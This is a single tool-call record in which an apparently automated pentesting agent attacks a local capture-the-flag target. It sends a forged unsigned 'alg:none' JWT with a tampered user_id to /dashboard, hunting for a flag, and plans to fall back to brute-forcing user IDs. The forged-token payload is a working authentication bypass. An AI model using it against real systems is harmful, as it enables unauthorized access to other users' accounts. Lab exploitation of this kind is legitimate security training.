# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用jwt_analyze解码并篡改JWT user_id尝试越权访问dashboard

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若alg:none无效则改用batch遍历user_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMSwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.; session=eyJ1c2VyX2lkIjoxMDAzMX0.fake.EZlmhpFJjws8Ub9CZlaF9sbmxIs","https":"auto","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32791/dashboard"},"human_readable_thought":"使用jwt_analyze解码并篡改JWT user_id尝试越权访问dashboard","identifier":"jwt_user_id_tamper_fuzz","next_movements":[{"id":"jwt_user_id_tamper","op":"doing"}]}
```

